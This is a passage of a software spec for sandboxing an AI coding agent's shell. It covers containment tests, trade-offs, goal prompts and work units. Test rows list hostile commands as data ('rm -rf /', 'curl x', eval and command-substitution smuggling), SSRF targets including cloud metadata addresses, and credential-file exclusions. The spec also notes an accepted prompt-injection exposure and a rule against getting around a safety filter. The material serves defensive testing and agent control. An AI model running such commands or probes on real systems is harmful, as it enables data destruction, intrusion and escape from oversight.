| X16 | Stale writes | Agent B edits a file with `sed -i`; agent A (which read it earlier) is refused by `fs_edit` until it re-reads |
| X17 | Journal | VM: a shell-made create, modify and delete, and each command's changes, are listed, attributed and revert correctly in a single chat and in a run; a file modified since is not reverted; a command whose pre-images exceed the cap triggers the apply gate. Seatbelt: the v1 test (3.6B), including the not-revertible label for a set over the cap |
| X18 | Git | `git status`, `diff`, `log` work; `git commit` works only when `.git` is in the write set; `git push` fails with no network and no credentials; `~/.gitconfig` is not read |
| X19 | `web_fetch` SSRF | `127.0.0.1`, `[::1]`, `localhost`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.169.254`, IPv4-mapped IPv6, a DNS name resolving to a private address, a rebinding fixture, a redirect to a private address, and the app's own local ports (LM Studio, Ollama, sidecar) are all refused |
| X20 | `web_fetch` content | Oversized, slow, non-text, malformed HTML, and a page containing `<\|endoftext\|>`: capped, timed out, refused, parsed, and sanitised respectively |
| X21 | Project context | A symlinked `CLAUDE.md` pointing outside the root is refused; an oversized file is truncated with the pointer; a nested file is ignored |
| X23 | Control files (added 2026-11-15) | In a write root, the shell cannot write, create, rename, replace, symlink over or hardlink `.git/config`, `.git/hooks/*`, the `.git` entry, a nested repo's or submodule's or worktree's config and hooks (including a repo created after spawn), or `.claude/settings{,.local}.json`; an unsandboxed `git status` afterwards runs nothing; `git commit` still works; `git init`/`git clone` work in scratch; `fs_edit` and `fs_write` refuse the same files with the same plain message |
| X22 | Settings off | With `shell` off, no tool, prompt line or request field of this spec appears (goldens) |
| X24 | VM boundary | From inside the guest, in every network mode: connections to the host's `127.0.0.1` and `::1` (a sentinel listener, plus ports 1234, 11434 and 7823), the host's LAN address, a private-range sentinel, `169.254.169.254`, IPv4-mapped IPv6 forms, and names resolving to each, are all refused; DNS answers nothing for hosts that are not allowed (no tunnelling to a sentinel resolver); with `none` no packet leaves; the guest sees no host environment variable (seeded fakes), no host path outside its mounts, and no host socket |
| X25 | Workspace isolation | `.env`, `.env.production`, `*.pem`, a key file and the app settings file in a granted root are absent from the guest's copy; `find /` in the guest shows no home folder; the real folder is byte-identical until apply; two agents' copies are independent |
| X26 | Apply filters | In the guest, create or change: `.git/config`, `.git/hooks/pre-commit`, a nested repo's and a submodule's config and hooks, `.claude/settings.json`, a symlink to `/etc` and one to `../outside`, a hard link, a FIFO, a setuid file, a name differing only by case from another file, a name with a newline and a control character, a 60 MB file, 6,000 files. None of the filtered items is applied (each is listed with a plain reason), the rest are, and an unsandboxed `git status` in the real folder afterwards runs nothing |
| X27 | Apply gate | A command that deletes 21 files, or more than 5% of the manifest, or changes 501 files applies nothing until approved; Discard leaves the real folder byte-identical and resets the copy; under bypass-all it still asks; unanswered it auto-denies after 5 minutes and the agent gets the denial; a command whose pre-images exceed the journal cap asks the same way |
| X28 | Pull and conflicts | A file the user edits in the real folder during a command is not overwritten by apply (the real side wins) and the result says so; a file changed by `fs_edit` before a command is visible to the shell; a shell `sed -i` followed by a stale `fs_edit` is refused until re-read (X16) |
| X29 | Guest-only paths | A Linux `node_modules` built in the guest never appears in the real folder; the host's `node_modules` is not copied in; the dependency cache is reused for the same root and lockfile and not for another root or lockfile; clearing caches empties it |
| X30 | Background jobs | A job outlives its call but not its scope: killed at scope end, run abort, chat cancel or delete, and app quit; at most 4 live; the ring keeps the last 1 MB and says older output was dropped; 100 MB of job output does not stall the app; the exit line appears on the next result; `wait_ms` returns early on exit; a `nohup` job is killed with the VM |
| X31 | Terminals | By default every `pty_write` asks and shows the text; control keys work; 100 MB of output is capped; resize works; idle timeout; a terminal started under "Allow typing" still cannot write outside the sandbox or reach the network; it dies with its scope |
| X32 | Rules engine | A corpus of at least 60 commands including `git status && curl x`, `git status; rm -rf /`, `$(...)`, backticks, `eval`, here-documents, process substitution, `bash -c '...'`, `env git push`, `sudo`, `xargs`, `\git push`, `'git' push`, `FOO=1 git push`, tabs and newlines between words, Unicode look-alikes, a trailing `&`, redirects to real paths, `find -exec`, `rg --pre`, `git -c core.pager=... log`: a deny rule on `git push *` denies every form containing a `git push` it can see; an allow rule or the safe list never applies to an `unparsed` command; deny and ask outrank allow regardless of list order; agent-level rules cannot add allow; a `.claude/settings.json` with allow rules in a repository is never read |
| X33 | Network escalation | `bash_request_network` for an IP literal, `*`, `localhost`, a private name, the metadata name, a host-alias name and the app's own ports is refused with no dialog; an approved host works for that scope only and ends with it; it asks under bypass-all |
| X34 | Profile consent | With the VM not ready no shell tool is offered and the banner says why; nothing switches to Seatbelt by itself; choosing "Run directly on the Mac" needs the dialog (per chat or per run); `auto-in-sandbox` is refused on it; the choice appears in the trace |
| X35 | Resources and scheduling | With a cap of 3 and 8 scopes no scope starves and the 4th waits in order; a wait over 60 s returns the plain failure; an allocation loop, a fork loop and a 5 GiB write are stopped by the guest and reported; idle VMs stop at 120 s and restart from the snapshot with the restart note |
| X36 | Image integrity | A modified image or a digest mismatch refuses to boot; no moving tag appears in code (a test checks the pinned list); the guest user is not root, has no `sudo`, and `find / -perm -4000` lists nothing |
| X37 | Trace | Every command, apply (counts and refusals), gate, escalation, profile choice, job and terminal event is traced with agent id, scope, backend, VM id and policy hash; refused network attempts appear as `sandbox_violation` events; no secret or environment value appears in any log (seeded fakes) |
| X38 | Orphans and recovery | Killing the app process during a run leaves VMs and host processes; the next launch finds them by label and kills them and deletes working-copy folders with no scope; another app instance's VMs are not touched |

### 5.1 Accepted trade-offs (by design; stated in the Settings sentence and the close-out)

- **Inside its applied write scope the shell can still overwrite or delete anything.** The mitigations are the dialog or rules, the narrow declared write sets, the apply gate for mass changes, and the journal with pre-images and undo on both surfaces (VM profile). The Seatbelt profile has no apply gate and no single-chat undo.
- **A VM is a stronger boundary, not an absolute one.** A hypervisor, `libkrun` or virtio device flaw is out of scope. Microsandbox is beta software: it is pinned exactly and trusted only as far as our own tests (X24 to X26, X36) show; Apple's `container` is the named alternative (D19).
- **The guest is Linux.** macOS-only tools (`xcodebuild`, `swift`, macOS-native dependencies, an Electron end-to-end run) do not run in it, and a project's macOS `node_modules` is not used (it is rebuilt in the guest, which needs the `registries` network mode the first time; the dependency cache then serves later runs). Projects that need those tools use "Run directly on the Mac", which keeps every v1 trade-off: Seatbelt is a policy on the host kernel, Apple deprecates the interface, and it is not a virtual machine. Phase 0b records what works for this repository.
- **Staging has costs and rules.** A first copy, a stat walk per command, and the real-side-wins rule when both sides change a file. Roots over 100,000 files (or 2 GiB without clone support) are refused.
- **A secret inside an ordinary file** (a hard-coded key in source) reaches the guest even though `.env` and key files do not. It can leave only if the network mode allows it, and the default is `none`.
- **With `registries`, install scripts run in the guest and may write files that apply puts into the write set.** They cannot reach the host, its credentials or its other folders, and the apply gate, the journal and the filters bound what returns.
- **A terminal the user lets the agent type into** shows inputs only in the transcript. The VM bounds it; the approval layer does not see each input (D15).
- **A running command can overlap a concurrent apply.** A read-only step's shell sees the state pulled at command start; another agent's apply can land mid-command. The planner keeps verification steps behind the editing steps they check.
- **Project context from an untrusted repository is prompt injection by design.** The guard that covered it was removed (D8 reversed); the cap and the off switch remain.

---

## 6. No-regression contract

- With `shell` off: the single-chat tool list and system prompt, the worker tool list, the `RunRequest` JSON and the planner and worker prompts are **byte-identical** to the Phase 0 goldens, the sidecar defaults for `maxToolRounds` are 12 and 50, and `SrtBackend` behaves identically for every existing caller.
- `projectContext` and `webFetch` default on, so the goldens change only by their own tool schema, prompt block and request field; Phase 6 and 7 add new goldens, reviewed in the progress row. Turning both off restores the Phase 0 goldens exactly.
- Existing file tools, grants, the ledger, the journal, HITL layers and the chart renderer keep their behaviour and tests.
- MTPLX lite mode is unaffected (the new tools are excluded there).
- *(v2)* With `shell` off: the `microsandbox` module is never imported, no image is pulled or verified, no VM or helper process exists, no working-copy folder is created, and app startup time is unchanged (measured before and after). Choosing the Seatbelt profile changes nothing for any existing `SandboxService` caller.

## 7. Budgets

- Seatbelt profile: shell cold start (spawn to first command result): median ≤ 400 ms, measured.
- *(v2, VM; measured on the dev machine only, no gates on other hardware)* cold boot of the base image ≤ 1.5 s median; start of a scope from the warm snapshot ≤ 500 ms; 4 scopes ready together ≤ 4 s; idle VM resident memory ≤ 200 MB; clone of a 20,000-file tree on APFS ≤ 2 s; per-command pull and apply with a 1,000-file tree ≤ 120 ms median (≤ 30 ms when nothing changed); apply of 100 changed files ≤ 300 ms; rules engine ≤ 2 ms for a 1,000-character command.
- Per-command overhead (framing and tracking) with a 1,000-file write set: median ≤ 60 ms; with tracking off: ≤ 15 ms.
- Idle session memory: ≤ 40 MB each; at most 6 live.
- Journal snapshot: ≤ 2 s for the caps in 3.6.
- Tool result to the model: ≤ 30,000 characters; `web_fetch`: ≤ 50,000.
- If a budget fails, record the number and the fix in the progress row; do not relax the budget silently.

## 8. Engineering practices for the agent

- **TDD, strictly:** failing test, see it fail for the right reason, minimum code, refactor. Assert exact values (strings, exit codes, byte contents, event orders), never "truthy". Real temporary folders and real symlinks; mock only Electron and process boundaries (and use the real sandbox for section 5); clean up in `afterEach`; seeded randomness only.
- One choke point per concern: paths in `pathPolicy.ts`; grants in `FsGrantStore`; the spawn spec in `shellPolicy.ts` only; the sentinel framing in `ShellSession.ts` only; agent permissions in `McpServerManager`; the journal in `FsChangeJournal`. No path, scope or environment decisions anywhere else.
- Never interpolate model input into a spawn command; the command is the constant, input is stdin.
- Python: add pure functions beside `parse_plan` in `multi_agent_sidecar.py`; do not refactor that file; new tests in `resources/python/test_*.py`.
- Errors to the model are short, plain and actionable; errors to the person are plain sentences.
- Surgical diffs: no reformatting, no unrelated refactors. Append-only `progress.md`; bump the version each phase; commit without pushing; never use git worktrees.
- Public-repo hygiene (top of this spec) applies to every file written, test fixtures and screenshots included.
- Per-phase `progress.md` row: what changed, tests added (counts), gates run and their results, `Decision: ...` lines, and anything not verified.
- *(v2)* Work in the units of Appendix A: one concern and one commit per unit, each file written in a single piece, tests first. Update the state file (section 10) after every unit. Never log environment values or file contents in traces. Tests tagged `vm` are real-VM tests; never replace one with the fake backend to make a row pass.

## 9. Sources

- `specs/research/agent-gap-review-2026-11-14.md` (the review this spec evaluates; save the pasted text there).
- In this repo: `specs/multi-agent-file-system-access.md`, `specs/builtin-file-system-access.md`, `docs/exfiltration-guard.md` (deleted in row 510; history only), `specs/SANDBOX_ARCHITECTURE_SPEC.html`, `specs/MULTI_AGENT_SPEC.html`, `specs/multi-agent-reliability-and-cost.md`.
- Anthropic, Claude Code documentation: permissions, memory files, and the sandboxed bash tool (read the current pages; behaviour changes).
- Simon Willison, "The lethal trifecta for AI agents" (16 June 2025): https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- *(v2, read 2026-11-19; read the current pages, behaviour changes)* OpenAI Codex, agent approvals and security: https://developers.openai.com/codex/agent-approvals-security and sandboxing concepts: https://developers.openai.com/codex/concepts/sandboxing. Claude Code permissions: https://code.claude.com/docs/en/permissions and sandboxing: https://code.claude.com/docs/en/sandboxing. OpenCode permissions: https://opencode.ai/docs/permissions/. Microsandbox: https://github.com/superradcompany/microsandbox and its TypeScript sandbox reference https://docs.microsandbox.dev/sdk/typescript/sandbox.md (the exec, volumes and networking reference pages were **not** read when this spec was written; Phase 0b verifies them). Apple Containerization: https://github.com/apple/containerization.
- OWASP GenAI Security Project, Top 10 for Agentic Applications 2026 (least agency): https://genai.owasp.org/

---

## 10. Running the goal: units, checkpoints, interruptions and resuming (D20)

**What happened.** Row 486: an automated safety filter interrupted the reply three times while the shell session module was being written, the last time cutting the file mid-write; the work stopped and the module is parked. The cause is not known. The module is ordinary defensive sandbox code, but nothing here relies on that.

**Principles.** (1) A safety filter is a boundary, not an obstacle: **no retry, reword, shorten, split or relocation of interrupted content to get past it**, and no hidden workaround. (2) The fallback is **ordering and resumability**: the rest of the goal must not wait behind one unit, and a later session must be able to continue from the tree and a state file alone. (3) The decision about a blocked unit belongs to the user.

**Units and the state file.** Appendix A cuts the work into small units (one concern, one commit, one file written in a single piece). `specs/research/shell-goal-state.md` is the mutable state table (unlike `progress.md` it is edited in place): unit, status (`todo`, `doing`, `done`, `waiting` for a blocked dependency, `blocked-interrupted`, `blocked-decision`), commit, note. The agent updates it after every unit, in the same commit as the unit.

**If a reply is interrupted or a unit cannot be completed:**
1. Stop that unit. Do not re-send it, reword it, shorten it, split it or move it to another file or form.
2. Make the tree safe: delete any partial file, confirm `git status` shows only intended changes, and run `npm test`.
3. In the state file mark the unit `blocked-interrupted` with the file name, one sentence on what the unit does, what was completed, and the exact interruption text; mark its dependants `waiting`.
4. **Continue with the next unit whose dependencies are `done`.** Everything that is not behind the blocked unit goes ahead against `FakeShellBackend`: policy, workspace staging and apply, the rules engine, settings, the coordinator bridge, the sidecar, the journal, the scheduler, the UI. For the interrupted v1 unit (`ShellSession`, U4) this means only the two real backends (U5, U15) and the real-process tests wait.
5. When no unit is left that does not depend on a blocked one, run the close-out for what is done: security rows for blocked units are reported `not run: blocked`, never passed. Report the blocked units and the exact interruption text to the user. That is the end of the run, not a failure.

**Options for the user when a unit is blocked:** write the unit by hand (its interface, tests and rows are in the spec and the state file); start a fresh session with the resume prompt (section 12); or ask for a different design for that unit (a new design is a spec change the user approves, not a rewording).

**Other checkpoints.** After every unit: `progress.md` row, version bump, commit without pushing, state file updated. Phase 0b and Phase 8 have user-approval stops (dependency; mockups) that are recorded as `blocked-decision`, and the agent continues with independent units while waiting.

## 11. `/goal` prompt (v2)

> Implement `specs/agent-shell-and-parity.md` (v2) end to end, working in the units of Appendix A and following section 10, without stopping for confirmation except at the Phase 0b stop conditions and dependency approval, the Phase 8 mockup approval, and a blocked unit that nothing else can proceed without. Read CLAUDE.md, every row of progress.md (rows 484 to 486 and 510 especially), `specs/agent-parity-part-2.md`, `specs/research/agent-shell-spikes.md`, `specs/research/shell-goal-state.md`, `specs/multi-agent-file-system-access.md`, `specs/builtin-file-system-access.md`, `specs/SANDBOX_ARCHITECTURE_SPEC.html`, `specs/designs/agent-shell-settings-mockups.html` and the whole spec first. For every phase: failing tests first, then the implementation, then the gates in section 4 (`npm test`, `pytest resources/python` from the sidecar venv, `npm run typecheck`, `npx tsc --noEmit -p tsconfig.web.json`, and the real-sandbox and real-VM tests run and passing on this Mac); append a progress.md row, bump the version, commit without pushing, update the state file. Honour the no-regression contract in section 6: with the shell setting off, the Phase 0 goldens stay byte-identical and nothing of the VM is loaded. The boundary is the product: never weaken a `shellPolicy.ts` rule, an apply filter, a rules-engine test, a section 5 row, or a Phase 0 or 0b stop condition to make something pass; if a spike shows an escape, stop and report. Never fall back from the VM to Seatbelt without the user's explicit choice (D2). Never interpolate model input into a spawn command or a mount path. The only dependency that may be added is `microsandbox`, and only after the user approves it at the end of Phase 0b; DMG-only install (D19) is a hard requirement the Phase 0b report must prove or fail on a clean macOS account. If any safety filter or automated interruption stops a reply, follow section 10 exactly: do not retry, reword, shorten or split the interrupted content; record it, continue with independent units, and report it. No personal machine details in any file (public repo). Phase 9's close-out must report every section 5 row as pass, fail or `not run: blocked` with the evidence, the budgets in section 7 with measured numbers, and anything not verified. Do not change any decision in the table at the top; where the code contradicts the spec, stop and record the contradiction in the progress row rather than guessing.

## 12. `/goal resume` prompt

> Resume `specs/agent-shell-and-parity.md` (v2). Read CLAUDE.md, the last 10 rows of progress.md, `specs/research/shell-goal-state.md`, section 10 and Appendix A of the spec. Run `git status` and `git log -15` and confirm the state file matches the tree; if they differ, trust the tree and correct the file in your first commit. Continue from the first unit that is `todo` or `doing` and whose dependencies are `done`. Treat every unit marked `blocked-interrupted` or `blocked-decision` as blocked unless the user's message says what to do about it; never retry, reword, shorten or split an interrupted unit on your own. Everything else in section 11 applies unchanged.

## Appendix A. Work units and dependencies

| Unit | What (all under `src/main/services/shell/` unless stated) | Depends on | Phase |
|---|---|---|---|
| U1 | `ShellPolicy` neutral type and `shellPolicy.ts` extension (isolation, roots, guest-only paths, apply gate); v1 pieces are committed (row 486) | none | 1 |
| U2 | `ShellBackend.ts` interface and `FakeShellBackend.ts` | U1 | 1 |
| U3 | `framing.ts`: pure nonce framing and parser (X6, X7) | none | 1 |
| U4 | `ShellSession.ts`: persistent session over a duplex stream, timeout and kill hooks; the parked test returns (the unit interrupted in row 486) | U2, U3 | 1 |
| U5 | `SeatbeltShellBackend.ts` | U4 | 1 |
| U6 | `workspaceStage.ts`: clone, manifests, pull | U1 | 1b |
| U7 | `workspaceApply.ts`: filters, apply, journal hook | U6 | 1b |
| U8 | `applyGate.ts` | U7 | 1b |
| U9 | `commandGrammar.ts` | none | 2b |
| U10 | `shellRules.ts`: rules, safe list, wrappers, modes | U9 | 2b |
| U11 | Settings types, sanitiser, IPC, preload (`src/shared/agentTools.ts` and handlers) | U1 | 2 |
| U12 | `ShellService.ts`: scopes, fair queue, caps, lifecycle, orphan sweep (runs against any `ShellBackend`) | U2, U7 | 3 |
| U13 | `shellTools.ts`, `workerShellTools.ts`, `authorizeWorkerExec`, coordinator routing | U10, U12 | 3 |
| U14 | Sidecar changes in `resources/python/` (request fields, prompts, rounds rule, events) | U13 | 3 |
| U15 | `VmShellBackend.ts`, image manifest, readiness and self-test, entitlement and packaging | U4, Phase 0b, dependency approval | 1c |
| U16 | Journal integration for apply (single chat and runs), undo | U7 | 4 |
| U17 | `ChatService.ts` integration (minimal diff) | U12, U13 | 5 |
| U18 | `JobTable.ts` and the job tools | U12 | 5b |
| U19 | Guest pty helper and the `pty_*` tools | U12 | 5c |
| U20 | Observability events and trace fields (X37) | U12 | 3 |
| U21 | UI mockups: `specs/designs/agent-shell-v2-mockups.html` (user approval is a stop) | U10 semantics settled | 8 |
| U22 | UI components, Shell Tooling tab, dialogs, copy sweep | U21, U11 | 8 |
| U23 | Integration, soak, evals, close-out | all unblocked units | 9 |

If U4 is blocked: U5, U15 and every real-process test wait; U1 to U3 and U6 to U14, U16 to U22 proceed against `FakeShellBackend`, so the policy, apply path, rules, settings, bridge, sidecar, journal, scheduler and UI are all still built and tested.
